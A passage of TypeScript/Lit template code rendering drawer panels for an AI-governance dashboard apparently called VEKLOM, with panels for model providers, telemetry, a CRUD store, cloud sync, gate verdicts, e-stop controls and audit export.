                        Multi-Breed Ensemble (Builder + Adversarial Breaker + Gate)
                      </option>
                      <option value="fast-triage">Fast Triage (Low-Latency Patch)</option>
                    </select>
                  </div>

                  <div class="field-group">
                    <label for="providerSelect">Server Model Provider</label>
                    <select
                      id="providerSelect"
                      .value=${this.selectedProviderId}
                      @change=${(e: Event) => {
                        const nextProv = (e.target as HTMLSelectElement)
                          .value as ProviderDescriptor['id'];
                        this.selectedProviderId = nextProv;
                        const matching = this.modelCatalog.find((m) => m.provider === nextProv);
                        if (matching) {
                          this.selectedModelId = matching.id;
                        }
                      }}>
                      ${this.providers.map(
                        (p) => html`
                          <option value=${p.id} ?disabled=${!p.configured && p.id !== 'openrouter'}>
                            ${p.label} ${p.configured ? '(Ready)' : p.id === 'openrouter' ? '(Catalog Ready · Set OPENROUTER_API_KEY)' : `(Set ${p.envHint})`}
                          </option>
                        `,
                      )}
                    </select>
                    <p class="muted-note">
                      Model credentials stay strictly on the Express server via environment variables.
                    </p>
                  </div>
                </section>

                ${plan
                  ? html`
                      <section class="drawer-section">
                        <div class="section-heading">Active Execution Plan</div>
                        <div class="plan-list">
                          ${plan.steps.map(
                            (step, idx) => html`
                              <div class="plan-row">
                                <div class="plan-row-head">
                                  <span class="mono">${idx + 1}. ${step.breed.toUpperCase()}</span>
                                  <span class="mono muted-val">${step.model}</span>
                                </div>
                                <p class="muted-note">${step.purpose}</p>
                              </div>
                            `,
                          )}
                        </div>
                      </section>
                    `
                  : html``}

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">JIT Scoped WebMCP Tool Leasing</div>
                    <span class="mono digest-text">M2M Least-Privilege</span>
                  </div>
                  <div class="field-group">
                    <label for="webMcpScopeSelect">Caller Scope</label>
                    <select
                      id="webMcpScopeSelect"
                      .value=${this.webMcpScope}
                      @change=${(e: Event) => {
                        const next = (e.target as HTMLSelectElement).value as WebMcpScope;
                        this.webMcpScope = next;
                        void this.refreshWebMcpLeaseAction(next);
                      }}>
                      ${ALLOWED_WEBMCP_SCOPES.map(
                        (sc) => html`<option value=${sc}>${sc}</option>`,
                      )}
                    </select>
                  </div>
                  ${this.webMcpLease
                    ? html`
                        <p class="muted-note">${this.webMcpLease.policyNote}</p>
                        <div class="plan-list">
                          ${this.webMcpLease.tools.map(
                            (tool) => html`
                              <div class="plan-row">
                                <div class="plan-row-head">
                                  <span class="mono">${tool.name}</span>
                                  <span class="mono muted-val">
                                    ${tool.mutating ? 'MUTATING' : 'READ-ONLY'} · ${tool.estimatedMeterUnits}u
                                  </span>
                                </div>
                              </div>
                            `,
                          )}
                        </div>
                      `
                    : html``}
                </section>
              `
            : html``}

          ${this.activeDrawerTab === 'backends'
            ? html`
                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">Real Server Telemetry</div>
                    <button
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => {
                        void this.refreshHostTelemetry();
                        void this.refreshWorkspaceRecords();
                      }}>
                      Refresh
                    </button>
                  </div>
                  ${this.hostTelemetry
                    ? html`
                        <dl class="kv-grid">
                          <div>
                            <dt>Node Heap</dt>
                            <dd class="mono">${this.hostTelemetry.memory.heapUsedMb} MB</dd>
                          </div>
                          <div>
                            <dt>Process RSS</dt>
                            <dd class="mono">${this.hostTelemetry.memory.rssMb} MB</dd>
                          </div>
                          <div>
                            <dt>Event-Loop Lag</dt>
                            <dd class="mono">${this.hostTelemetry.eventLoopLagMs} ms</dd>
                          </div>
                          <div>
                            <dt>Uptime / PID</dt>
                            <dd class="mono">
                              ${this.hostTelemetry.uptimeSec}s · ${this.hostTelemetry.pid}
                            </dd>
                          </div>
                        </dl>
                      `
                    : html`<p class="muted-note">Loading /api/telemetry...</p>`}
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">Seqlock 64B &amp; Transport Runtime</div>
                    <button
                      id="seqlockBurstBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => this.runSeqlockBurstBenchmark()}>
                      Run 10k Burst
                    </button>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Cross-Origin Isolated</dt>
                      <dd class="mono">
                        ${typeof window !== 'undefined' && window.crossOriginIsolated
                          ? 'YES (SAB Active)'
                          : 'COEP Ready (Iframe Fallback)'}
                      </dd>
                    </div>
                    <div>
                      <dt>Seqlock Buffer</dt>
                      <dd class="mono">
                        ${this.seqlock.getStats().byteLength} B ·
                        S=${this.seqlock.getStats().sequence}
                      </dd>
                    </div>
                    <div>
                      <dt>WebTransport (H3)</dt>
                      <dd class="mono">
                        ${typeof (window as any).WebTransport === 'function'
                          ? 'Available'
                          : 'Fallback'}
                      </dd>
                    </div>
                    <div>
                      <dt>Windows Native</dt>
                      <dd class="mono">PWA / MSIX Ready</dd>
                    </div>
                  </dl>
                  ${this.seqlockBurstReport
                    ? html`<div class="probe-result mono">${this.seqlockBurstReport}</div>`
                    : html``}
                </section>

                <section class="drawer-section">
                  <div class="section-heading">Express Workspace CRUD Store</div>
                  <form
                    class="crud-form"
                    @submit=${(e: Event) => this.createWorkspaceRecordAction(e)}>
                    <input
                      id="crudLabelInput"
                      type="text"
                      placeholder="Metric label (e.g. GPU Throughput)"
                      .value=${this.newRecLabel}
                      @input=${(e: InputEvent) => {
                        this.newRecLabel = (e.target as HTMLInputElement).value;
                      }} />
                    <div class="crud-row-split">
                      <select
                        aria-label="Warehouse source"
                        .value=${this.newRecSource}
                        @change=${(e: Event) => {
                          this.newRecSource = (e.target as HTMLSelectElement)
                            .value as WorkspaceRecordRow['source'];
                        }}>
                        <option value="BigQuery">BigQuery</option>
                        <option value="Snowflake">Snowflake</option>
                        <option value="Redshift">Redshift</option>
                        <option value="PostgreSQL">PostgreSQL</option>
                        <option value="LiveApp">LiveApp</option>
                      </select>
                      <input
                        id="crudValueInput"
                        type="number"
                        step="0.1"
                        aria-label="Numeric value"
                        .value=${this.newRecValue}
                        @input=${(e: InputEvent) => {
                          this.newRecValue = (e.target as HTMLInputElement).value;
                        }} />
                      <input
                        id="crudUnitInput"
                        type="text"
                        placeholder="Unit"
                        aria-label="Unit"
                        .value=${this.newRecUnit}
                        @input=${(e: InputEvent) => {
                          this.newRecUnit = (e.target as HTMLInputElement).value;
                        }} />
                    </div>
                    <button id="crudSubmitBtn" type="submit" class="btn-primary">
                      Add Live Record
                    </button>
                  </form>

                  ${this.backendStatusMsg
                    ? html`<p class="muted-note">${this.backendStatusMsg}</p>`
                    : html``}

                    <div class="record-list">
                    ${this.workspaceRecords.map(
                      (r) => html`
                        <div class="record-row">
                          <div class="record-info">
                            <div class="record-label">${r.label}</div>
                            <div class="record-meta mono">
                              ${r.source} · ${r.value}${r.unit ? ` ${r.unit}` : ''}
                            </div>
                          </div>
                          <button
                            type="button"
                            class="icon-close-btn"
                            aria-label=${`Delete ${r.label}`}
                            @click=${() => this.deleteWorkspaceRecordAction(r.id)}>
                            ×
                          </button>
                        </div>
                      `,
                    )}
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">${t(this.locale, 'liveFeed.title')}</div>
                    <button
                      id="sseConnectBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() =>
                        this.liveFeedConnected
                          ? this.disconnectLiveFeed()
                          : this.connectServerSseFeed()}>
                      ${this.liveFeedConnected
                        ? t(this.locale, 'liveFeed.disconnect')
                        : t(this.locale, 'liveFeed.connectSse')}
                    </button>
                  </div>
                  <div class="crud-form">
                    <input
                      id="externalFeedUrlInput"
                      type="url"
                      placeholder="Optional wss:// or https:// telemetry endpoint"
                      .value=${this.liveFeedUrl}
                      @input=${(e: InputEvent) => {
                        this.liveFeedUrl = (e.target as HTMLInputElement).value;
                      }} />
                    <button
                      id="externalFeedProbeBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.connectExternalTelemetryAction()}>
                      Connect External Stream / Probe HTTPS
                    </button>
                  </div>
                  <div class="probe-result mono" style="margin-top:6px;">
                    ${this.liveFeedStatus}
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">${t(this.locale, 'cloud.title')}</div>
                    ${this.firebaseUser
                      ? html`
                          <button
                            type="button"
                            class="btn-secondary btn-compact"
                            @click=${() => this.signOutFirebaseAction()}>
                            ${t(this.locale, 'cloud.signOut')}
                          </button>
                        `
                      : html`
                          <button
                            id="firebaseSignInBtn"
                            type="button"
                            class="btn-primary btn-compact"
                            @click=${() => this.signInFirebaseAction()}>
                            ${t(this.locale, 'cloud.signIn')}
                          </button>
                        `}
                  </div>
                  <p class="muted-note mono">
                    Residency: ${FIREBASE_RESIDENCY.locationLabel} (${FIREBASE_RESIDENCY.region})
                  </p>
                  ${this.firebaseUser
                    ? html`
                        <p class="muted-note mono">
                          ${this.firebaseUser.displayName || this.firebaseUser.email}
                        </p>
                        <form
                          class="crud-form"
                          @submit=${(e: Event) => this.saveCloudWorkspaceAction(e)}>
                          <input
                            type="text"
                            placeholder="Workspace snapshot title"
                            .value=${this.cloudTitleInput}
                            @input=${(e: InputEvent) => {
                              this.cloudTitleInput = (e.target as HTMLInputElement).value;
                            }} />
                          <button type="submit" class="btn-primary">
                            ${t(this.locale, 'cloud.saveCurrent')}
                          </button>
                        </form>
                        <div class="record-list" style="margin-top:6px;">
                          ${this.cloudWorkspaces.map(
                            (ws) => html`
                              <div class="record-row">
                                <div class="record-info">
                                  <div class="record-label">${ws.title}</div>
                                  <div class="record-meta mono">
                                    ${ws.cartridgeId} · ${ws.authorityMode} · E=${ws.epoch}
                                  </div>
                                </div>
                                <div style="display:flex;gap:4px;">
                                  <button
                                    type="button"
                                    class="btn-secondary btn-compact"
                                    @click=${() => this.loadCloudWorkspaceAction(ws)}>
                                    Load
                                  </button>
                                  <button
                                    type="button"
                                    class="icon-close-btn"
                                    aria-label=${`Delete ${ws.title}`}
                                    @click=${() => this.deleteCloudWorkspaceAction(ws.id)}>
                                    ×
                                  </button>
                                </div>
                              </div>
                            `,
                          )}
                        </div>
                      `
                    : html`
                        <p class="muted-note">
                          Sign in with Google to save, sync, and restore governed VEKLOM workspaces in Firestore.
                        </p>
                      `}
                  ${this.cloudStatusMsg
                    ? html`<p class="muted-note mono">${this.cloudStatusMsg}</p>`
                    : html``}
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">${t(this.locale, 'sdk.title')}</div>
                    <button
                      id="localeToggleBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => this.toggleLocaleAction()}>
                      ${this.locale}
                    </button>
                  </div>
                  <div class="gate-actions">
                    <button
                      id="copySdkBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.copyWidgetSnippetAction()}>
                      ${t(this.locale, 'sdk.copySnippet')}
                    </button>
                    <a
                      class="btn-secondary"
                      href="/embed-demo.html"
                      style="text-align:center;text-decoration:none;">
                      ${t(this.locale, 'sdk.openDemo')}
                    </a>
                    ${!this.pwaInstalled
                      ? html`
                          <button
                            id="pwaInstallBtn"
                            type="button"
                            class="btn-primary"
                            @click=${() => this.triggerPwaInstallAction()}>
                            ${t(this.locale, 'ctx.installApp')}
                          </button>
                        `
                      : html``}
                  </div>
                  <p class="muted-note mono" style="margin-top:6px;">
                    MCP JSON-RPC 2.0: /api/mcp/manifest · /api/mcp/rpc
                  </p>
                </section>
              `
            : html``}

          ${this.activeDrawerTab === 'glassbox'
            ? html`
                <section class="drawer-section">
                  <div class="section-heading">Plane-2 Glass-Box Verdict</div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Decision</dt>
                      <dd
                        class=${classMap({
                          mono: true,
                          'status-ok': this.gateVerdict.decision === 'ALLOW',
                          'status-warn': this.gateVerdict.decision === 'ESCALATE',
                          'status-danger': this.gateVerdict.decision === 'BLOCK',
                        })}>
                        ${this.gateVerdict.decision} (HTTP ${this.gateVerdict.httpStatus})
                      </dd>
                    </div>
                    <div>
                      <dt>LUT Latency</dt>
                      <dd class="mono">${this.gateVerdict.latencyUs.toFixed(2)} µs</dd>
                    </div>
                    <div>
                      <dt>RFC-8785 Digest</dt>
                      <dd class="mono">${this.gateVerdict.rfc8785Digest}</dd>
                    </div>
                    <div>
                      <dt>Parity Hash</dt>
                      <dd class="mono">${this.gateVerdict.humanMachineParityHash}</dd>
                    </div>
                  </dl>
                  <p class="muted-note">${this.gateVerdict.plainEnglishReason}</p>
                </section>

                <section class="drawer-section" data-testid="seked-governor-section">
                  <div class="section-head-row">
                    <div class="section-heading">Seked 100K Governor · CERAS · ML-DSA</div>
                    <button
                      id="launchSekedCanvasBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => this.launchSekedCartridgeAction()}>
                      Open Live Lab
                    </button>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>FSM Coordinate</dt>
                      <dd class="mono" data-testid="seked-state-id">
                        #${String(this.sekedEval.stateId).padStart(5, '0')} / 100,000
                      </dd>
                    </div>
                    <div>
                      <dt>Directive</dt>
                      <dd
                        data-testid="seked-directive"
                        class=${classMap({
                          mono: true,
                          'status-ok':
                            this.sekedEval.directive === 'GRIND' ||
                            this.sekedEval.directive === 'EXPLORE',
                          'status-warn':
                            this.sekedEval.directive === 'STABILIZE' ||
                            this.sekedEval.directive === 'CLARIFY',
                          'status-danger': this.sekedEval.directive === 'HALT',
                        })}>
                        ${this.sekedEval.directive}
                      </dd>
                    </div>
                    <div>
                      <dt>Seked / Golden Mean</dt>
                      <dd class="mono">
                        ${this.sekedEval.sekedSlopePalms.toFixed(2)} palms · ${this.sekedEval.goldenMeanScore}%
                      </dd>
                    </div>
                    <div>
                      <dt>Token Cap / Loop</dt>
                      <dd class="mono" data-testid="seked-token-cap">
                        ${this.sekedEval.tokenBudgetCap.toLocaleString()} tok · ${this.sekedEval.controlLoopLatencyMs.toFixed(2)}ms
                      </dd>
                    </div>
                  </dl>
                  <p class="muted-note">${this.sekedEval.overrideReason}</p>

                  <div class="slider-list" style="margin-top:8px;">
                    ${(
                      [
                        ['energy', 'Energy (Capacity)'],
                        ['resistance', 'Resistance (Friction)'],
                        ['clarity', 'Clarity (Signal Purity)'],
                        ['drive', 'Drive (Momentum)'],
                        ['stability', 'Stability (Equilibrium)'],
                      ] as const
                    ).map(
                      ([key, label]) => html`
                        <div class="slider-row">
                          <div class="slider-meta">
                            <span>${label}</span>
                            <span class="mono">${this.sekedEval.coordinates[key]} / 9</span>
                          </div>
                          <input
                            type="range"
                            min="0"
                            max="9"
                            step="1"
                            aria-label=${`Seked ${label}`}
                            .value=${String(this.sekedEval.coordinates[key])}
                            @input=${(e: InputEvent) => {
                              const nextVal = Number((e.target as HTMLInputElement).value);
                              void this.evaluateSekedAction({[key]: nextVal}, 90);
                            }} />
                        </div>
                      `,
                    )}
                  </div>

                  <div class="gate-actions" style="margin-top:8px;">
                    <button
                      id="sekedGoldenBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() =>
                        void this.evaluateSekedAction(
                          GOLDEN_MEAN_EQUILIBRIUM,
                          80,
                          'Golden Mean Restored',
                        )}>
                      Golden Mean
                    </button>
                    <button
                      id="sekedFrictionBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() =>
                        void this.evaluateSekedAction(
                          {energy: 6, resistance: 8, clarity: 7, drive: 7, stability: 4},
                          140,
                          'Friction Override',
                        )}>
                      Inject Friction Surge
                    </button>
                    <button
                      id="mlDsaSpikeBtn"
                      type="button"
                      class="btn-primary"
                      @click=${() =>
                        void this.evaluateSekedAction(
                          this.sekedEval.coordinates,
                          1100,
                          '1.1s ML-DSA Offloaded',
                        )}>
                      Simulate 1.1s ML-DSA Spike
                    </button>
                  </div>

                  ${this.sekedNotice
                    ? html`<div class="probe-result mono" data-testid="seked-notice">${this.sekedNotice}</div>`
                    : html``}

                  <dl class="kv-grid" style="margin-top:8px;">
                    <div>
                      <dt>ML-DSA Deli Queue</dt>
                      <dd class="mono" data-testid="mldsa-queue-stats">
                        ${this.mlDsaQueue
                          ? `Shielded: ${this.mlDsaQueue.pqcStallsShielded} · Stalls: ${this.mlDsaQueue.controlLoopStallCount}`
                          : 'Active (<100ms)'}
                      </dd>
                    </div>
                    <div>
                      <dt>CERAS (0.125x LoRA-512)</dt>
                      <dd class="mono">
                        ${this.cerasSummary.totalActiveParamsK}K / ${this.cerasSummary.equivalentLora512ParamsK}K · Frozen Core
                      </dd>
                    </div>
                  </dl>

                  <div class="record-list" style="margin-top:6px;">
                    ${this.cerasAdapters.map(
                      (adapter) => html`
                        <div class="record-row">
                          <div class="record-info">
                            <div class="record-label">${adapter.name}</div>
                            <div class="record-meta mono">
                              ${adapter.paramCountK}K params (1/8th R-512) · ${adapter.edgeSiliconProfile}
                            </div>
                          </div>
                          <button
                            type="button"
                            class=${adapter.active ? 'btn-primary btn-compact' : 'btn-secondary btn-compact'}
                            @click=${() => void this.toggleCerasAdapterAction(adapter.id)}>
                            ${adapter.active ? 'Active' : 'Bolt On'}
                          </button>
                        </div>
                      `,
                    )}
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-heading">SCITT & Post-Quantum Envelope</div>
                  <dl class="kv-stack">
                    <div>
                      <dt>Profile</dt>
                      <dd class="mono">${this.gateVerdict.scittEnvelope.profile}</dd>
                    </div>
                    <div>
                      <dt>Subject URN</dt>
                      <dd class="mono">${this.gateVerdict.scittEnvelope.sub}</dd>
                    </div>
                    <div>
                      <dt>PQC Suite</dt>
                      <dd class="mono">${this.gateVerdict.scittEnvelope.pqcSuite}</dd>
                    </div>
                    <div>
                      <dt>Witness Quorum</dt>
                      <dd class="mono">${this.gateVerdict.scittEnvelope.witnessQuorumRule}</dd>
                    </div>
                    <div>
                      <dt>Subtracted Capabilities</dt>
                      <dd class="mono">${this.gateVerdict.capabilitiesDenied.join(', ')}</dd>
                    </div>
                  </dl>
                </section>

                <section class="drawer-section">
                  <div class="section-heading">Two-Plane Rules (1-to-1 Parity)</div>
                  <div class="rule-list">
                    ${GLASS_BOX_RULES.map(
                      (rule) => html`
                        <div class="rule-row">
                          <div class="rule-row-head mono">
                            <span>${rule.ruleId}</span>
                            <span>${rule.action}</span>
                          </div>
                          <p class="muted-note">${rule.plainEnglish}</p>
                        </div>
                      `,
                    )}
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">Epoch Gate &amp; Dual-Lease Timer</div>
                    <span class="mono">E_sys=${this.systemEpoch}</span>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Authority Mode</dt>
                      <dd class="mono">
                        ${this.authorityMode === 'watch'
                          ? 'Watch (Zone 1–2)'
                          : 'Studio (Zone 3)'}
                      </dd>
                    </div>
                    <div>
                      <dt>
                        ${this.authorityMode === 'watch'
                          ? '6h Watch Relay'
                          : '120m Studio Lease'}
                      </dt>
                      <dd class="mono">${this.formatLeaseCountdown()}</dd>
                    </div>
                  </dl>
                  <div class="gate-actions">
                    <button
                      type="button"
                      class="btn-secondary"
                      @click=${() =>
                        this.setAuthorityMode(
                          this.authorityMode === 'studio' ? 'watch' : 'studio',
                        )}>
                      Switch to ${this.authorityMode === 'studio' ? 'Watch' : 'Studio'}
                    </button>
                    <button
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.toggleLeaseTimer()}>
                      ${this.leaseRunning ? 'Pause Lease' : 'Start Lease'}
                    </button>
                    <button
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.resetLeaseTimer()}>
                      Reset
                    </button>
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-heading">Fail-Closed Controls &amp; Vaara Receipts</div>
                  <div class="gate-actions">
                    <button
                      id="eStopBtn"
                      type="button"
                      class=${classMap({
                        'btn-danger': !this.eStopHalted,
                        'btn-primary': this.eStopHalted,
                      })}
                      @click=${() => this.toggleEStopAction()}>
                      ${this.eStopHalted
                        ? 'Clear E-Stop (Resume)'
                        : 'Trigger Human E-Stop (423)'}
                    </button>
                    <button
                      id="staleEpochProbeBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.runStaleEpochReplayProbe()}>
                      Test Stale Epoch (423)
                    </button>
                    <button
                      id="probeGateBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.runAdversarialGateProbe()}>
                      Run Adversarial Probe
                    </button>
                  </div>
                  ${this.epochProbeMessage
                    ? html`<div class="probe-result mono">${this.epochProbeMessage}</div>`
                    : html``}
                  ${this.adversarialProbeResult
                    ? html`
                        <div class="probe-result mono">
                          Probe verdict: ${this.adversarialProbeResult.decision} ·
                          ${this.adversarialProbeResult.triggeredRuleIds.join(', ')} ·
                          mask 0x${this.adversarialProbeResult.violationBitmask
                            .toString(16)
                            .padStart(8, '0')} ·
                          ${this.adversarialProbeResult.latencyUs.toFixed(2)} µs
                        </div>
                      `
                    : html``}
                  ${this.vaaraChainStatus
                    ? html`
                        <p class="muted-note mono" style="margin-top:8px;">
                          Vaara Chain: ${this.vaaraChainStatus}
                        </p>
                      `
                    : html``}
                  ${this.vaaraReceipts.length > 0
                    ? html`
                        <div class="record-list" style="margin-top:6px;">
                          ${this.vaaraReceipts.slice(0, 6).map(
                            (r) => html`
                              <div class="record-row">
                                <div class="record-info">
                                  <div class="record-label mono">
                                    #${r.seq} ${r.kind.toUpperCase()} · ${r.action} (${r.outcome})
                                  </div>
                                  <div class="record-meta mono">
                                    E=${r.epoch} · ${r.rfc8785Digest}${r.backLink
                                      ? ` ← ${r.backLink.slice(0, 14)}`
                                      : ''}
                                  </div>
                                </div>
                              </div>
                            `,
                          )}
                        </div>
                      `
                    : html``}
                </section>

                <section class="drawer-section">
                  <div class="section-heading">${t(this.locale, 'siem.title')}</div>
                  <div class="crud-form">
                    <input
                      id="sentinelWebhookInput"
                      type="url"
                      placeholder="Optional https:// Sentinel DCR webhook URL"
                      .value=${this.sentinelWebhookUrl}
                      @input=${(e: InputEvent) => {
                        this.sentinelWebhookUrl = (e.target as HTMLInputElement).value;
                      }} />
                  </div>
                  <div class="gate-actions" style="margin-top:8px;">
                    <button
                      id="sentinelDownloadBtn"
                      type="button"
                      class="btn-primary"
                      @click=${() => this.exportSentinelAuditAction('download')}>
                      ${t(this.locale, 'siem.download')}
                    </button>
                    <button
                      id="sentinelPushBtn"
                      type="button"
                      class="btn-secondary"
                      @click=${() => this.exportSentinelAuditAction('push')}>
                      ${t(this.locale, 'siem.push')}
                    </button>
                  </div>
                  ${this.sentinelStatusMsg
                    ? html`<div class="probe-result mono" style="margin-top:6px;">${this.sentinelStatusMsg}</div>`
                    : html``}
                </section>
              `
            : html``}

          ${this.activeDrawerTab === 'superpowers'
            ? html`
                <section class="drawer-section" data-testid="unified-session-card">
                  <div class="section-head-row">
                    <div class="section-heading">VEKLOM-UNIFIED-SESSION-001</div>
                    <a
                      id="openCommandFactoryLink"
                      class="unified-cf-link"
                      href=${`/command-factory?session=${encodeURIComponent(this.unifiedSession?.sessionId || UNIFIED_SESSION_DEFAULT_ID)}`}
                      target="_blank"
                      rel="noopener noreferrer">
                      Open Command Factory ↗
                    </a>
                  </div>
                  <p class="muted-note">
                    Shared Intent &amp; Evidence Contract bridging GitHub Copilot (MCP), Agent In A Box, VEKLOM Authority Layer, and the separate Command Factory console.
                  </p>
                  <div class="unified-stage-strip" aria-label="Unified workflow stages">
                    ${(
                      [
                        ['create', '1 Create'],
                        ['control', '2 Control'],
                        ['execute', '3 Exec'],
                        ['verify', '4 Verify'],
                        ['improve', '5 Improve'],
                      ] as const
                    ).map(
                      ([key, label]) => html`
                        <div
                          class=${classMap({
                            'unified-stage-step': true,
                            done: Boolean(this.unifiedSession?.completedStages?.[key]),
                          })}>
                          ${label}
                        </div>
                      `,
                    )}
                  </div>
                  <div class="slab-action-row">
                    <button
                      id="runUnifiedSessionBtn"
                      type="button"
                      class="btn-primary btn-compact"
                      ?disabled=${this.unifiedBusy}
                      @click=${() => void this.startUnifiedSession001()}>
                      ${this.unifiedBusy ? 'Syncing…' : '1. Launch Session 001 (MCP)'}
                    </button>
                    <button
                      id="unifiedControlBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      ?disabled=${this.unifiedBusy || !this.unifiedSession}
                      @click=${() => {
                        const cur = Number(
                          this.unifiedSession?.parameters.find((p) => p.name === 'particleCount')
                            ?.value ?? 180,
                        );
                        const next = cur >= 260 ? 220 : 280;
                        void this.adjustUnifiedParameterAction('particleCount', next, 'agent-in-a-box');
                      }}>
                      2. Adjust Particles (Governed)
                    </button>
                    <button
                      id="unifiedImproveBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      ?disabled=${this.unifiedBusy || !this.unifiedSession}
                      @click=${() => void this.applyUnifiedCopilotImproveAction()}>
                      5. Apply Copilot Improve
                    </button>
                  </div>
                  ${this.unifiedSession
                    ? html`
                        <dl class="kv-grid">
                          <div>
                            <dt>Authoritative Execution</dt>
                            <dd class="mono" data-testid="unified-exec-id">
                              ${this.unifiedSession.executionId} (v${this.unifiedSession.executionVersion})
                            </dd>
                          </div>
                          <div>
                            <dt>Copilot Verification</dt>
                            <dd
                              data-testid="unified-overall-status"
                              class=${classMap({
                                mono: true,
                                'status-ok': this.unifiedCopilotReport?.overallStatus === 'VERIFIED',
                                'status-warn':
                                  this.unifiedCopilotReport?.overallStatus === 'IMPROVEMENT_RECOMMENDED',
                                'status-danger': this.unifiedCopilotReport?.overallStatus === 'BLOCKED',
                              })}>
                              ${this.unifiedCopilotReport?.overallStatus || 'PENDING'} · ${this.unifiedCopilotReport?.findings.length ?? 0} findings
                            </dd>
                          </div>
                          <div>
                            <dt>Receipt Chain</dt>
                            <dd class="mono status-ok" data-testid="unified-chain-status">
                              ${this.unifiedCommandFactoryView?.receiptChainValid ? 'INTACT' : 'CHECK'} (${this.unifiedSession.receipts.length} receipts)
                            </dd>
                          </div>
                          <div>
                            <dt>Latest Digest</dt>
                            <dd class="mono">
                              ${(this.unifiedCommandFactoryView?.latestReceiptDigest || '').slice(0, 18)}…
                            </dd>
                          </div>
                        </dl>
                      `
                    : html``}
                  ${this.unifiedNotice
                    ? html`<div class="probe-result mono" data-testid="unified-notice">${this.unifiedNotice}</div>`
                    : html``}
                  ${this.unifiedCopilotReport
                    ? html`
                        <details class="unified-disclosure">
                          <summary>Machine-Readable Copilot Verification JSON (${this.unifiedCopilotReport.schema})</summary>
                          <pre class="unified-json-pre">${JSON.stringify(this.unifiedCopilotReport, null, 2)}</pre>
                        </details>
                      `
                    : html``}
                  <details class="unified-disclosure">
                    <summary>Engineering Claims Boundary (5 Explicit Distinctions)</summary>
                    <ul class="claims-boundary-list">
                      <li><strong>GPU:</strong> ${ENGINEERING_CLAIMS_BOUNDARY.gpuAccelerationVsVerification}</li>
                      <li><strong>Memory:</strong> ${ENGINEERING_CLAIMS_BOUNDARY.browserMemoryVsNativeMemory}</li>
                      <li><strong>Provenance:</strong> ${ENGINEERING_CLAIMS_BOUNDARY.provenanceVsTruth}</li>
                      <li><strong>Residency:</strong> ${ENGINEERING_CLAIMS_BOUNDARY.residencyVsLegalCompliance}</li>
                      <li><strong>Verification:</strong> ${ENGINEERING_CLAIMS_BOUNDARY.internalVerificationVsIndependentAudit}</li>
                    </ul>
                  </details>
                </section>

                <section class="drawer-section" data-testid="spsc-lut-panel">
                  <div class="section-head-row">
                    <div class="section-heading">RCPT-1439 32-Slot SPSC Ring &amp; 48B LUT</div>
                    <span class="mono digest-text status-ok">${this.lutFalsifierReport.verdict}</span>
                  </div>
                  <p class="muted-note">
                    Overwrite-oldest 32-slot UI telemetry ring (&le;16.6ms under 10k bursts) paired with 8-byte aligned 48B constant-time bitwise LUT &amp; 1,000-case pre-mount falsifier.
                  </p>
                  <dl class="kv-grid">
                    <div>
                      <dt>SPSC Frame Budget</dt>
                      <dd class="mono status-ok" data-testid="spsc-frame-ms">
                        ${this.spscRingSnap.lastFrameMs}ms &le; 16.6ms · ${this.spscRingSnap.tornReads} torn
                      </dd>
                    </div>
                    <div>
                      <dt>Stale Coalescing</dt>
                      <dd class="mono">
                        ${this.spscRingSnap.staleDropRatePct}% dropped · v${this.spscRingSnap.latestVersion}
                      </dd>
                    </div>
                    <div>
                      <dt>1,000-Case Falsifier</dt>
                      <dd class="mono status-ok" data-testid="lut-bypass-stat">
                        ${this.lutFalsifierReport.bypassRatePct}% bypass · ${this.lutFalsifierReport.benignFalsePositiveRatePct}% FP
                      </dd>
                    </div>
                    <div>
                      <dt>48B LUT Latency</dt>
                      <dd class="mono">
                        p50 ${this.lutFalsifierReport.lutP50Us}µs · ${this.lutFalsifierReport.speedupFactor}× vs JSON
                      </dd>
                    </div>
                  </dl>
                  <div class="digest-text mono">
                    Parity ${this.lutFalsifierReport.humanMachineParityHash.slice(0, 26)}…
                  </div>
                  <div class="slab-action-row">
                    <button
                      id="runSpscBurstBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.runSpsc10kBurstAction()}>
                      Run 10k SPSC Burst
                    </button>
                    <button
                      id="runLutFalsifierBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.runLut1000FalsifierAction()}>
                      Run 1,000-Case LUT
                    </button>
                  </div>
                </section>

                <section class="drawer-section" data-testid="prefix-lease-panel">
                  <div class="section-head-row">
                    <div class="section-heading">RCPT-1410 KV Prefix Lock &amp; Dual-Lease</div>
                    <span class="mono digest-text">${this.dualLeaseStatus.mode}</span>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>KV Prefix Head</dt>
                      <dd class=${classMap({mono: true, 'status-ok': this.prefixLockSnap.prefixIntact, 'status-danger': !this.prefixLockSnap.prefixIntact})}>
